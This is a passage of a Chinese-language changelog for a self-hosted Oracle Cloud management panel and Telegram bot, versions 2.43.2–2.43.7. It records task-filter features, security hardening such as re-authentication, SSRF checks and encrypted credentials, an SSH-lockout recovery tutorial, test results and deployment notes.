- **机器人侧上限同步 50→200（对齐网页端）**：验证时发现机器人撞段重试上限仍是 50（`tgbot/handlers_extra.py` 的 `MAX_CHANGEIP_RETRIES` 与 `changeip.retries_prompt` / `retries_invalid` 文案），与网页/后端 200 不一致，一并对齐：常量 50→200，中英文案“1–50”→“1–200”（`tgbot/i18n.py`），机器人测试里 51 为越界值的断言改成 201，并新增 150 在新上限内须接受的断言（`tests/test_bot_change_ip_prefix.py`）。
- **任务管理四档筛选（2026-12-09 用户定，双端同做）**：任务管理页默认只显示正在运行的任务，历史记录不再默认全量出现；四档切换——正在运行（默认，`pending` + `running`）、失败（`failed`）、成功（`done`）、全部任务（含 `cancelled` 与未知状态）。分桶口径双端共用同一套规则：已取消与未知状态只进「全部任务」，不进其他三档；非法档位回落默认运行档。网页端 `web/templates/tasks.html` 表格上方加 `#task-filters` 四按钮（默认 `running` 带 `btn-primary` 高亮）、空状态标题改按档位动态填（`#task-empty-title`）；`web/static/js/tasks.js` 加 `currentFilter` 与 `filterTasks`，切换只重渲染不重载页面，点行展开日志、取消（仅运行中行）/删除（仅已结束行）均不受筛选影响，轮询仍按全量列表判运行中（每 5 秒，切到失败档期间轮询不停），语言切换后档位不变。机器人端菜单 21 改名「任务管理」：`tgbot/services.py` 新增 `filter_tasks` / `normalize_task_filter`（`handle_tasks` 改从 `TASKS.list_all()` 取全量再分桶，不再用只含 `running` 的 `TASKS.running()`），`tgbot/keyboards.py` 键盘顶部加四个筛选按钮（当前档 `✅`，取消按钮仍只挂 `pending`/`running` 任务，刷新回调 `o:tasks:<档位>` 保留当前档），`tgbot/handlers_extra.py` 新增 `task_filter_callback`（`t:filter:<档位>`，走现有 `_reply` 路径删旧发新、单条替换），`tgbot/bot.py` 注册 `^t:filter:` 处理器；标题与空文案按档位分（`tasks.title_failed/title_success/title_all`、`tasks.none_failed/none_success/none_all`）。`tgbot/i18n.py` 与 `web/static/js/i18n.js` 的 `tasks.filter_*` / `tasks.empty_*` 等键中英双语齐全，网页 `tasks.intro` 补筛选说明。只改展示层：不改 `tgbot/task_store.py`、`web/tasks.py`、`/api/tasks` 接口、任务状态机与实例创建逻辑，不新增后端接口。
- **任务列表 CPU 优化（与筛选同批）**：`TaskRegistry.list_all()` 共享文件从逐任务重读改为整文件只读一次（`task_store.load_records()` 一次 + 字典 O(1) 查，N 个任务省 N 次文件打开与 JSON 解析；取消标记同步语义不变）；网页 `render()` 加 `renderKey`/`lastRenderKey`，档位、展开项、语言与任务数据都未变时跳过重复 DOM 渲染，筛选按钮 DOM 只查一次缓存复用，单行状态只算一次供徽标与按钮共用，`all` 档直接返回原列表不再复制。轮询频率（5 秒）与任务数据结构不变。
- **升版到 v2.43.7**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.7，MBOT_PINNED_COMMIT 仍留空（tag 未推送，待填）；版本断言同步改对。
- **测试**：任务筛选定向（test_task_store、test_tgbot_handlers_extra、test_v1220_cpu_tasks、test_web_pages、test_web_api）与换 IP 定向（test_change_ip_reauth_v2437、test_change_ip_prefix、test_web_instance_ops、test_network）共 536 项，535 通过，1 失败为既有基线 test_no_real_secrets_in_rendered_html（/instances 换 IP 前缀占位，v2.42.1 已记录，非本次引入）；机器人侧对齐后另跑 test_bot_change_ip_prefix、test_tgbot_i18n、test_change_ip_prefix 共 117 项全过（含新增 150 在新上限内须接受的断言）；全量 5263 项（884 秒），3 失败、0 错误、1 跳过——3 个失败全是基线已有的测试名（脱敏 test_repo_tree_passes ×2，命中 1222 处与基线一致；test_no_real_secrets_in_rendered_html），0 新增失败；基线里的 test_v237_sftp_rescue 6 个错误本次本地全量未复现（单跑 26 项全过）。JS：tasks.js、i18n.js、app.js、instances.js 均通过 node --check。脱敏：test_repo_tree_passes 命中 1222 处，与基线一致，0 新增；任务筛选改动本身 0 新增命中（i18n.js / tgbot/i18n.py 的 8 处命中是既有换 IP 前缀文案 `changeip.*` / `instances.change_ip_prefix*`，非本次新增；新增文件 test_change_ip_reauth_v2437.py 0 命中）。
- **部署**：已部署到 .160 验证（v2.43.7）：部署前备份 `/root/rbot-clone-backup-20261209-v2437-pre.tar.gz`、确认 venv 存在、面板 116 个任务 0 运行中；rsync 按排除清单（含锚定 `/docs/`），0 删除，`.rbot-clone.env`、`.rbot-clone-admin-password`、`oci_config`、venv 均完好；重启后 web 与 bot 均为 active，`VERSION` 2.43.7；登录页 200（公网与本机）；静态文件核对无误（tasks.js 含 currentFilter/TASK_FILTERS、i18n.js 含 reauth 与 tasks 键、app.js 含 withReauth、instances.js 校验 200、模板 max="200"、四 data-filter 按钮、机器人 MAX_CHANGEIP_RETRIES=200）。GitHub 未推（tag 未打，MBOT_PINNED_COMMIT 待填）。浏览器真机验证待做：任务页四档切换+默认 running+5 秒轮询、换 IP 弹框上限 200、批量终止上重新认证弹框。

## [2.43.6] - 2026-12-09

本版是修订版（修订号 +1）：救机区新增“锁定后恢复 SSH”教程（2026-12-09 .129 启动盘手术实测）+ 升版。只改 staging 树，部署到 .160 验证；GitHub 不推（v2.43.5 跳过：任务筛选功能可能占用该号）。

- **救机区新增“锁定后恢复 SSH（加用户密钥、密码默认关）”教程**：2026-12-09 .129（demo 服务器）SSH 自 12-08 起连不上，经启动盘手术恢复，全程照实写成教程。面板救机区新增卡片，按当前语言加载静态片段（`web/static/docs/ssh-lockout-tutorial-zh.html` / `-en.html`，正文中文、标题中英双语），步骤：停机 → 拆启动盘（挂载记录 ID 即实例 OCID）→ 以数据盘挂到同一可用性域的辅助机 → `lsblk` 定位根分区 → 挂载核对 `authorized_keys`（用户公钥已在就不重复加）→ `sshd_config` 里 `PasswordAuthentication yes` 改 `no`（`conf.d` 无覆盖；chroot 内 `sshd -t` 报 `Exec format error` 属 ARM 辅助机 + x86 磁盘的架构差，预期内）→ `umount` → 拆盘（`volume-attachment detach` 的 `--wait-for-state` 只接受 work-request 状态 SUCCEEDED，不能传 DETACHED）→ 启动盘装回 → 开机 → 验证（密钥通、密码报 `Permission denied (publickey)`、清 stale known_hosts）。教程另记两处实测发现，未修：面板 CPU/OS 检测走全局默认端口、UFW 只放行 SSH 与 443。机器人端 `/rescue` 菜单同步加“🔑 锁定后恢复 SSH”按钮（`rs:sshlock`，纯文本教程）。测试：新增 9 个（`tests/test_ssh_lockout_tutorial.py` 8 个：片段 4 个——11 节齐全、无真实值、实测关键点、面板样式，面板接线 3 个，机器人 1 个；`tests/test_tgbot_rescue.py` 新增 `rs:sshlock` 回调 1 个，键盘断言同步加 `rs:sshlock`）。
- **密码重置是已实施的串行控制台兜底（范围变更，2026-12-09 03:58 用户定）**：原定“密码重置跳过”改为密钥 + 密码重置两件都做（第二次 boot 卷手术并行进行）。教程相应改写：随机强密码已设好、只存面板里该实例的凭据记录，**只给串行控制台登录用**（串行登录不走 sshd_config）；sshd 仍是 `PasswordAuthentication no`，SSH 只走密钥。教程全文不写任何密码值。
- **部署同步修正（rsync 排除未锚定）**：`--exclude='docs/'` 未锚定，会把 `web/static/docs/` 也排除（新教程片段同步不到 .160 测试副本才发现）；已改成锚定 `--exclude='/docs/'`，只排仓库根目录 docs（同 2026-12-07 `test_v200_web.py` 的教训）。生产部署与测试副本同步一并改。
- **升版到 v2.43.6**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.6，MBOT_PINNED_COMMIT 仍留空（tag 未推送，待填）；版本断言 5 处（VERSION、README 顶部、install.sh、deploy.sh、client_ops、supply_chain 审计）同步改对。
- **测试隔离修复（两处既有测试在 .160 上挂，与本次改动无关）**：① `tests/test_watchdog_script.py` 的 `test_sshd_config_fallback` 只 mock 了主配置 `/etc/ssh/sshd_config`，`_read_sshd_port_files` 读 drop-in 优先，.160 的 `00-mbot-port.conf` 里真实自定义 `Port` 会盖掉假配置的 2222；测试里 drop-in 路径改判无文件。② `tests/test_web_boot_shrink.py` 的 `test_success_starts_task`：.160 上 `/root/.ssh/rbot_guard` 真实存在，路由优先用守护密钥、多传 `key_filename`，用例只测密码路径；测试里该路径改判不存在（其余路径委托真实 `exists`）。两处只改测试隔离，不动产品代码。
- **测试**：全量 5247 个（5238 基线 + 新增 9 个），652 秒，7 失败、6 错误、0 跳过：3 失败为已知基线（脱敏 `test_repo_tree_passes` ×2，1222 处命中、与基线一致 0 新增；`/instances` 含已知基线 IP 的 `test_no_real_secrets_in_rendered_html`），6 错误为已知环境产物（`test_v237_sftp_rescue` ×6）；其余 4 失败是 `test_network` 批量取公网 IP 的并发顺序抖动（批量路径结果顺序不定，同一模块单独跑也在 1–3 个之间抖动，第一轮全量只抖出 2 个；本次改动未碰 `oci/network.py` 与该测试文件），不属新增失败；两处 .160 主机态测试隔离问题已在本版修掉（见上条），第二轮全量里这两项已通过。
- **部署**：部署到 .160 验证（v2.43.6）；GitHub 不推。

## [2.43.4] - 2026-12-09

本版是修订版（修订号 +1）：安全修复与性能优化合集（P0-4 代理 fail-closed、P0-5 CLI/配置路径校验、P0-6 SDK 导入失败不永久缓存、批量终止补二次认证与实例名确认、MCP 白名单、SSL 检查拒内网/元数据/非法端口；三处 I/O 线程池复用、CPU/OS JSON 5 秒短读缓存）。只改 staging 树，部署到 .160 验证；GitHub 推送 v2.43.4 另行决定（GitHub 主分支已是 v2.43.3）。

- **P0-4 OCI 代理校验失败改为拒绝启用（fail-closed）**：`oci/client.py` 的 `_proxy_use_time_ok` 以前在 `web.security` 导入失败时宽泛吞掉异常、按“可启用”处理（校验模块缺失时静默放行内网代理，SSRF 校验被绕过）；现在记录错误并返回拒绝结果、缓存 15 秒；代理复核缓存 TTL 由 60 秒降到 15 秒，缩短配置变更后旧结果停留窗口；默认代理文件由旧部署路径改到当前部署树内的数据目录（`_PROJECT_ROOT/web/data/oci_proxy.json`）。测试：新增 3 个（导入失败必须拒绝、默认文件在当前部署树、TTL 为 15 秒）。
- **P0-5 OCI CLI 与配置路径校验收紧**：`oci/client.py` 的 `validate_oci_cli_path` 先经 `os.path.realpath()` 解析符号链接，再校验普通文件与可执行权限；属主只允许 root（UID 0）或当前进程 UID；拒绝组/其他用户可写的 CLI 文件；保留父目录全局可写检查；校验通过返回解析后的真实路径（`OCIClient.__init__` 改用返回值）。配置路径新增 `_safe_oci_config_path`：展开用户目录并转绝对路径，已存在的目标必须是普通文件（目录、设备文件抛 `ValueError`），尚不存在的路径仍允许返回（保持后续写配置文件的原有契约）。测试：新增 4 个（组/其他可写 CLI 被拒绝、目录型配置路径被拒绝、缺失的普通文件路径仍接受、合法真实路径通过校验）。
- **P0-6 SDK 导入失败不再永久缓存**：`oci/client.py` 的 `_load_sdk` 以前首次导入失败就把错误写进程内永久缓存，之后每次调用直接抛缓存的错误、永不重试；现在 `ImportError` 不再写入永久缓存，下次调用重新尝试导入（SDK 后装或偶发导入失败后可恢复），异常用 `raise ... from exc` 保留原始上下文；加载仍在 `_SDK_LOCK` 内执行，避免并发加载重复替换模块状态。未做：`sys.modules` / `sys.path` 彻底隔离重构列为后续独立项。测试：新增 1 个（首次导入失败后第二次调用可重试）。
- **批量终止补二次认证与实例名确认（P0-12 批量口绕过）**：`web/routes/instances.py` 的批量操作路由 `batch()` 以前只有登录校验：`confirm=true` 就能批量删机删引导卷，绕过了单台终止的二次认证 + 实例名确认。修法：路由接入 `require_recent_auth`（10 分钟内重新认证）；`BatchBody` 新增 `confirm_names` 映射；批量终止时服务端逐台调 `get_instance()` 取当前显示名，请求中的确认名与当前名不一致时返回 400、不调 `batch_terminate()`；未提供名称确认、名称错误、实例不存在都不会进入删除执行路径。测试：新增 1 个（名称不匹配返回 400、删除函数未被调用），`test_batch_terminate_with_confirm` 改为带 `confirm_names`。
- **MCP 区域与 compartment 白名单**：`mcp_server.py` 新增 `_allowlist` / `_validate_allowed`：环境变量 `MBOT_OCI_REGION_ALLOWLIST` 与 `MBOT_OCI_COMPARTMENT_ALLOWLIST`（逗号分隔）；未配置时只允许服务端默认区域与默认 compartment；调用方传入非默认区域或 compartment 时必须命中白名单，未命中抛 `ValueError`；profile 仍由服务端固定、调用方传入的 profile 继续被忽略。测试：测试环境显式放行默认区域、测试区域、默认 compartment 与测试 compartment，现有成功透传用例在白名单约束下继续通过。
- **SSL 证书检查拒绝内网、元数据与非法端口**：`clouds/cloudflare.py` 新增 `_public_endpoint_addresses`：域名先做格式检查（拒绝含 `/`、`@` 或以 `-` 开头的非法主机名），再经 `socket.getaddrinfo()` 解析、用 `ipaddress` 判断地址类别，拒绝回环、私网、链路本地（含云元数据 169.254.169.254）、多播、保留段、未指定地址；`check_ssl_expiry` 校验端口必须是 1–65535 的整数；TLS 证书校验仍用 `ssl.create_default_context()`，未关闭证书校验。测试：新增 2 个（`127.0.0.1`、`10.0.0.5`、`169.254.169.254` 被拒绝且不创建连接；非法端口返回 API 错误），原有到期日、连接失败、TLS 错误、缺 `notAfter` 用例继续通过。
- **性能：三处 I/O 查询线程池改为模块级复用**：`web/oci_cache.py`（VNIC IP 映射 `_VNIC_POOL`）、`oci/network.py`（公网 IP 查询 `_IP_POOL`，5 路并行度不变）、`web/routes/instances.py`（实例列表双查询 `_LIST_POOL`，2 工作线程）。以前每次列表刷新都新建并关闭线程池；现在复用固定小池，线程只承担 I/O 型 OCI 查询，空闲线程常驻，避免重复创建与回收开销；结果顺序、缓存、单飞、后台检测逻辑均不变。
- **性能：CPU 型号与系统版本 JSON 增加 5 秒内存短读缓存**：`tgbot/cpu_model.py` 与 `tgbot/os_version.py` 在文件缓存之上加 5 秒内存短读缓存（`_MODEL_MEM_TTL` / `_OS_MEM_TTL` = 5.0），重复读取同一缓存字典时避免重复打开 JSON 文件与重复 `json.load()` 解析；保存、删除、清理条目成功写入文件后立即失效内存缓存，避免写后读到旧值；缓存字典按只读方式返回。TTL 很短，只为降低重复文件解析开销，不替代持久化 JSON 缓存。
- **测试**：相关 143 个测试全过（`tests.test_client`、`tests.test_cloudflare_ssl`、`tests.test_mcp_server`、`tests.test_phase5_web`，70 秒）；全量 5238 个（5227 基线 + 9 补丁新增 + 2 回归新增），840 秒，3 失败、6 错误、3 跳过，0 新增失败：3 失败均为已知基线（脱敏 `test_repo_tree_passes` ×2、已知基线 IP 的 `test_no_real_secrets_in_rendered_html`），6 错误均为已知环境产物（`test_v237_sftp_rescue` ×6，隔离 HOME 下 `.efi` 夹具找不到）。
- **补丁交付物修正（应用时发现，v2.43.4 追加修复）**：补丁的 5 秒短读缓存有两处缺陷，应用后全量测试挂死、4 个缓存测试失败，已修：① `tgbot/cpu_model.py` 与 `tgbot/os_version.py` 的 `_invalidate_*_mem_cache()` 在 save/delete/prune 已持 `_CACHE_LOCK` 时重入普通 `Lock`，死锁（全量跑到 `test_cpu_model` 的 `test_delete_removes_entry` 时挂住，faulthandler 定位到 `cpu_model.py:88` 的 `_invalidate_cpu_mem_cache` 等锁）；锁改成 `threading.RLock()`；② 内存短读缓存不区分缓存文件路径，测试换临时文件后仍读到旧路径脏数据；缓存字典增加 `path` 键，路径变化时重新读文件。新增 2 个回归测试（`test_save_delete_prune_no_deadlock_and_path_switch_fresh`，cpu_model 与 os_version 各 1 个）。另：MCP 白名单与既有用例冲突——`test_iam_audit_v2272` 的 `test_caller_profile_argument_is_ignored` 传 `us-sanjose-1`，未配置白名单时只许默认区域；用例里显式放行该区域（只测 profile 被忽略这一层）；版本断言 3 处（VERSION、README 顶部、deploy.sh 钉死 tag）与 `test_audit_20261130_supply_chain` 的空 COMMIT 用例（缺第 3 条 GPG mock）同步改到 v2.43.4。
- **部署**：部署到 .160 验证（v2.43.4）；GitHub 推送 v2.43.4 另行决定，暂不推。

## [2.43.3] - 2026-12-08

本版是修订版（修订号 +1）：修 MBOT_WEB_SECRET 未持久化——面板重启后已登录会话失效。只改 staging 树，不部署到 .160、不推 GitHub（等部署验证后再一起推；GitHub 主分支仍是 v2.42.2）。

- **MBOT_WEB_SECRET 未持久化，会话密钥每次重启都换（既有问题，用户 2026-12-08 定下个版本修）**：`web/config.py` 从环境变量 `MBOT_WEB_SECRET` 读会话密钥，未设置时启动时随机生成一个——每次重启密钥都变，所有已登录会话失效（.160 上跑 Python 时报的警告就是它）。根因是安装/部署流程没有补齐这一步：`install.sh` 的 `write_env_file` 只在新装建 env 文件时写这个值、文件已存在时直接返回不覆盖；`scripts/deploy.sh` 的 `cmd_install` / `cmd_upgrade` 只检查 env 文件存在、从不补缺失的键；.160 的 `.rbot-clone.env` 是 2026-11-28 rsync --delete 误删后手动重建的，重建时没带上这个值，之后多次部署也没人补。修法（三层，任一层都能独立兜底）：① 面板启动时自动补齐（`web/config.py` 新增 `_persist_session_secret`）：环境变量没有时先读 env 文件里已持久化的值；都没有时生成 `secrets.token_hex(32)` 并原子写进 env 文件（600 权限，已有非空值时不动、只有空值行时替换、文件不存在时不新建）；② `scripts/deploy.sh` 新增 `ensure_web_secret`（`openssl rand -hex 32` 生成，缺失/空值时追加，已有值时不动，失败只告警、不阻断升级），`cmd_install` 与 `cmd_upgrade` 在重启服务前各调一次；③ `install.sh` 同款 `ensure_web_secret`，主安装流程 `write_env_file` 之后与 nightly 自动升级重启服务前各调一次。首次切换会失效一次：从每次重启换随机密钥切到固定密钥，本次重启前登录的会话会失效一次（密钥变了），之后重启不再失效；这是预期行为。密钥只存部署专属的 env 文件（.rbot-clone.env / .mbot.env，600 权限），绝不进仓库、不进 rsync 同步列表。版本号升到 2.43.3：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.3，MBOT_PINNED_COMMIT 仍留空（tag 未推送，待填）。测试：新增 16 个（见测试行）。
- **DD 等待与初始化完成轮询由 30 秒改成 10 秒（只压空等，不动真实执行）**：`oci/dd_init.py` 的两个轮询常量 `DD_WAIT_POLL_SECONDS` 与 `INIT_RUN_POLL_SECONDS` 由 30 秒改成 10 秒，超时不变（DD 等待 30 分钟、初始化运行 60 分钟）。省的是检测滞后——面板每轮询一次才发现 DD/初始化已完成，轮询间隔越长、发现得越晚；改短后平均每段少等约 10 秒、产品侧整轮预计省约 20 秒（平均）。命令真还在执行时，下一个命令只能延后等它，不能省、不能跳；真实执行时间一分没动。用户 2026-12-08 22:05 澄清：压的是空余等待时间、锁死时间，10 分钟是目标不是死线，不要为了硬进 600 秒走捷径、牺牲可靠性、把时间固定死。
- **测试**：全量 5226 个测试（5210 基线 + 新增 16 个）、890 秒，失败 3 个、错误 7 个、跳过 3 个，0 新增失败：3 个失败均为已知基线（脱敏扫描 `test_repo_tree_passes` ×2，1222 处命中、与基线一致 0 新增；`/instances` 含已知基线 IP 的 `test_no_real_secrets_in_rendered_html`；README 顶部版本断言 `test_readme_top_version` 随版本号改对、本轮通过，不再是基线失败）；7 个错误中 6 个为已知环境产物（`test_v237_sftp_rescue` ×6，隔离 HOME 下 `.efi` 夹具找不到），另 1 个是已知测试顺序产物（`test_audit_20261130_group_b` 的 `test_unresolvable_domain_rejected`，setUp 里 `LOGIN_GUARD.reset()` 报 sqlite unable to open database file，v2.43.2 更新日志已记录为间歇出现、与本次改动无关）；跳过 3 个不变。新增 16 个：`tests/test_web_secret_ensure.py` 14 个（shell 真跑 6 个：deploy.sh / install.sh 的 `ensure_web_secret` 缺失补写、已有不动、空值替换、env 文件不存在不新建；`web/config.py` 子进程模拟重启 5 个：未设生成并持久化、重启后密钥不变、已设用环境变量值且文件不动、env 文件不存在回落随机、空值行替换；调用点 3 个）+ `test_install_script` 与 `test_phase5e_deploy` 各 1 个静态调用点断言。
- **未部署、未推送**：本次只改 staging 树，不部署到 .160、不推 GitHub；部署 v2.43.3 到 .160 时 `.rbot-clone.env` 会自动补上 MBOT_WEB_SECRET（面板启动时补齐），不用手动填。

## [2.43.2] - 2026-12-08

本版是修订版（修订号 +1）：P0 安全修复合集 + DD 提速 + netboot 官方 SHA256SUMS 比对。只改 staging 树，不部署到 .160、不推 GitHub（等部署验证与一轮 DD 测试后再一起推；GitHub 主分支仍是 v2.42.2）。

- **P0-1 钉死版本锚点**：`install.sh` / `scripts/deploy.sh` / `tgbot/client_ops.py` 三处 `MBOT_PINNED_TAG` 由 v2.29.1 改到 v2.43.2，`MBOT_PINNED_COMMIT` 暂留空 + TODO（v2.43.2 tag 未推送、尚无真实 commit；留空时只校验 tag，推送后用 `git ls-remote` 查真实 commit 填入三处）；新增测试断言 `MBOT_PINNED_TAG == VERSION`；删空 `monitor/` 目录；`docs/rbot-sh_client_bot.sh` 已核实被 GitHub 跟踪（main 分支），按要求未删。
- **P0-3 空名单 fail-closed + P1-14 CSRF 默认开 + P0-12/P1-18 删机确认与二次认证 + P0-8 换 IP 先建后删**：四处授权函数（`oci/iam_roles.py`、`oci/protected_admins.py`、`oci/iam_authz.py`、`oci/iam_auth.py`）加 `allow_empty_bootstrap=False` 哨兵，显式空集默认 fail-closed（只读），测试注入须显式传 `allow_empty_bootstrap=True`；CSRF 默认开启（`web/config.py` 默认 "1"，无 Origin/Referer 的写请求默认 403）；删机（terminate）要求 `confirm=true` 且 `confirm_name` 等于实例显示名 + 10 分钟内重新认证（`require_recent_auth`），重装、换 IP 同样接二次认证；换 IP 改先建新保留 IP 并绑定成功再删旧的（绑失败回滚；临时旧 IP 绑失败时报错明确写“旧 IP 已释放”并给旧 IP 地址/OCID 与新保留 IP；删前经 `on_old_ip_record` 回调写进持久任务记录；每步最多 3 次指数退避重试）。
- **P0-13/14 流量看门狗二选一 + vnstat 无数据只告警不熔断**：删 `scripts/oracle_traffic_ultimate.py`（明文 Bark、无限速模式），以加密版 `scripts/oracle_traffic_guard.py` 为唯一实现，引用全部改指；vnstat 无当月数据时当月出站按 0 计并置数据源不健康，不再回落网卡累计 TX，`check_traffic` 在数据源不健康时跳过熔断判定、只告警，连续无数据第 6 次升级告警。
- **P0-15 dd_security 半加固补齐**：`scripts/dd_security.sh` 的 apt 段 3 次重试、失败写 `/var/log/dd-security.failed` 并 exit 1、结尾写 `/var/log/dd-security.done`，`set -e` → `set -euo pipefail`，三处 cron 写入后校验；熔断 trip/reset 后 `netfilter-persistent save`，`is_circuit_broken` 改为状态文件与链规则同时成立才算熔断；熔断链放行 DNS 53/udp（8.8.8.8/1.1.1.1 与 v6 DNS），Bark 放行改为全部解析地址、每次 trip 前重新解析；`vps_security_guard.sh` 的 Bark Key 改读 `/root/.traffic_guard_bark`；dd_security 完成/失败标记的调用方接线仍待做（标记已就位；需在 `oci/dd_init.py` 里接，缺 `.done` 即报“加固未完成”——注意 `set_ssh_port` 失败等路径直接 exit 1、不写 `.failed`，所以不能只查 `.failed`）。
- **P0-2 DD host key 信任窗口**：DD 触发时清掉旧指纹（新增 `_drop_host_key`，只清 22 那把），DD 成功后新指纹经 `dd_host_key_unpinned` 事件写进持久任务记录；新增 `DD_REQUIRE_PINNED_FINGERPRINT` 开关（环境变量，默认关；开时无预期指纹即阻断）；完整闭环（可信指纹来源/面板人工核对 UI）未做——OCI 无 DD 后新系统指纹接口，串行控制台或元数据取指纹待验证，面板核对 UI 需任务状态机 + 前端改动，超出“改动要小”的范围（开关骨架已留好）。
- **P0-16 密码登录永不关**：新增 `disable_password_login_on_host`（写 drop-in → `sshd -t` → 重启 sshd → `sshd -T` 核实，失败只告警、不判 DD 失败；只在用户提供了自己的 SSH 公钥且复选框勾上时才关——guard 公钥不算，选密码时哪怕勾上也不关，防锁死）；创建页新增默认开启的选项（网页 + 机器人）。
- **P0-16 guard 公钥锁死修复（第 19 轮 DD 实测暴露，用户 2026-12-08 定规则）**：第 19 轮测试机没提供任何 SSH 公钥，DD 后密码登录还是被关了（驱动拿密码连报 publickey 拒绝）——根因是 `_dd_security_payload`（`web/tasks.py`）拼 keys 时总先加面板自己的 guard 公钥（`tgbot/cpu_policy.py` 的 `get_guard_public_key`，私钥在 .160 上、用户手里没有，是看门狗/一键 SSH 用的管理 key），`keys_added=1`，`_maybe_disable_password_login` 只看总数就关了密码。用户定规则：“新建实例的时候选密码，可以加密钥，但是不能关密码。选密钥的时候则可已关密码，加密钥。”即关密码须同时满足：(1) 用户提供了自己的 SSH 公钥（粘贴/生成内容或 `ssh_keys_file` 里的 key），(2) “DD 完成后关闭密码登录”复选框勾上；guard 公钥永远不计入。修法：`_dd_security_payload` 返回 4 元组 `(files, combined, keys, user_keys)`，user_keys 只含用户提供的 key；`oci/dd_init.py` 的 `add_ssh_keys` 返回 3 元组 `(added, present, error)`（present 计 ADDED + EXISTS），`run_dd_init` 新增 `user_ssh_keys` 参数、用户 key 先补、guard key 后补，`_maybe_disable_password_login` 只看用户 key 确认在表里（`user_keys_present > 0`）才关；两处调用方（`web/tasks.py`、`tgbot/handlers_extra.py`）均已传参，`start_dd_init` / `start_dd_trigger_and_init` 均已贯穿；`disable_password_login=False` 总开关行为不变。边界：用户 key 已在 authorized_keys 里（add 报 EXISTS、新增数为 0）也算在表里、关密码安全；只 guard key 或无任何 key 时不关，哪怕复选框勾着。判断以后端为准：表单复选框仍默认勾选（`create.html:218-221`、`create.py:300` 默认 True），后端忽略无用户 key 时的勾选；`web/routes/create.py` 的 P0-16 注释已按新规则改对；表单提示文案（“未补回任何公钥时保留密码登录”）现略不精确——只补 guard 公钥时密码同样保留，建议后续随 i18n 一起改措辞。测试：新增 4 个（见测试行）。
- **P0-10 root 密码明文落盘两处**：凭据库 Fernet 加密落盘（格式 `enc:v1:`，`cryptography==50.0.2` 已钉死），密钥按 `MBOT_CREDENTIAL_KEY` 环境变量 → env 文件 → 自动生成的 `.credential_key` 文件（0600）顺序取，旧明文读入时就地加密迁移；`grab_spec` 不再存明文密码，只存 `credential_ref`（待取回条目，7 天过期），恢复时 `resolve_grab_spec_credentials` 现取，取不回直接标失败；`tasks.json` 残留明文由 `migrate_stored_grab_specs` 在启动恢复时迁移。未做：通知本身仍带 root 密码明文（开机成功 TG/Bark 通知、DD 完成通知，2026-12-07 用户明确要求，本次只改落盘）；Fernet 密钥轮换无工具。
- **P0-11 /raninfo 一键重置管理员密码**：走 `confirm.py` 的 nonce 二次确认（目标绑定、10 分钟 TTL、单次消费），新密码只写哈希进 env + 明文只写密码文件（0600），不发进 Telegram，通知失败不重启服务，密码文件阅后即焚（“已取回”按钮删、24 小时过期删）。
- **P0-9 缩容按大小认盘 + P0-7 抢机无总超时**：缩容新增 `resolve_helper_devices_verified`——OCI 侧查 helper 的 volume-attachment 取新旧盘 OCID 对应的 device，helper 上 readlink 解析并复核容量与挂载状态，不一致拒绝 dd；调用方可显式传 `source_dev`/`target_dev`（仍复核）；抢机 `run()` 默认总时长 12 小时、最多 1440 次尝试，到限即停；“实例已建但后续步骤失败”的出口统一经 `_cleanup_orphan` 尝试终止并抛带完整 OCID 的 `GrabOrphanedInstanceError`（消息只留末 4 位）。
- **DD 提速（实测瓶颈）**：v2.43.1 五轮实测 DD 本身 330–376 秒，但 Debian 起来 → 面板 `ipv6_enabled` 事件约 14 分钟（初始化脚本 `dd_security.sh` 的 `wait_for_apt` 等 apt 锁最多 10 分钟 + apt 装包）。两处改动：① 圣何塞 InstallNET 加 `-mirror http://mirrors.ocf.berkeley.edu/debian`（Berkeley，加州，离圣何塞近；`selectMirror` 先试、不通 3 秒 fallback 到 deb.debian.org，fail-safe；安装器下载基础包与初始化脚本 apt 装包都走这个镜像）；② `dd_security.sh` 等锁之前先停掉/禁掉正在占锁的 `unattended-upgrades`/`apt-daily`，保留 `wait_for_apt` 兜底（锁还在就等，最多 10 分钟）。不动“初始化跑完 → 延时开启 → 发 `ipv6_enabled`”的顺序，不动 DD IPv6 修法（initrd 重新打包）。预期提速：apt 锁等待从最多 10 分钟降到接近 0，加上镜像加速，14 分钟的面板事件延迟应明显缩短（实测验证等 v2.43.2 部署后下一轮 DD 测试）。
- **DD 改进 ① netboot 官方 SHA256SUMS 比对（六项候选改进第 1 项，其余 ②–⑥ 暂缓）**：在现有安装器文件校验块（P1）里，按架构拉取 Debian 官方 SHA256SUMS，比对下载的 netboot `linux` / `initrd.gz` 的哈希。sums 源与 InstallNET 下载同源（圣何塞 Berkeley、其他区域 deb.debian.org），一律走 https；比对对象是 `/boot/vmlinuz` 与 pristine 件 `/tmp/initrd.img.gz`（见下条误报修复；初版误写成 `/boot/initrd.img`，该文件在 P1 时已被 InstallNET 在 L4504 打包过）；sums 拉不到、条目缺失、哈希对不上都明确报错、不静默跳过；只比对、不改下载流程。附带：内核 magic 按架构分开（arm64 认 `ARMd`，amd64 认 bzImage 的 `HdrS`，之前只认 `ARMd`、amd64 到这步必失败）。测试用 `DD_NETBOOT_ARCH` / `DD_NETBOOT_SUMS_FILE` 两个环境变量注入（不碰真实网络）。arm64/amd64 当前哈希已和线上 sums 复核一致。
